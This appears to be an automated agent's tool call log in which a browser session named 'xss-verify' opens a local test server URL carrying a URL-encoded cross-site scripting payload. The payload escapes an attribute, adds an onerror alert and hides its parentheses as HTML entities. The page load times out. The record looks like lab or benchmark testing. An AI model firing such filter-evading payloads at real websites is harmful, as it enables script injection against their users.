# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Task**: 1-4
- **Identifier**: browser_navigate_fixed_entity_
- **Call ID**: 3KlS6BPNwUrvo4gOt4jQs7ADPuI

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headless: "yes"
op: open
session: xss-verify
timeout: 15
url: http://127.0.0.1:32833/page?name=x%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%2F%2F
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] browser opened, session=xss-verify, headless=true
[error] failed to navigate to http://127.0.0.1:32833/page?name=x%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%2F%2F: wait page load: context deadline exceeded
``````````

## STDERR

(empty)
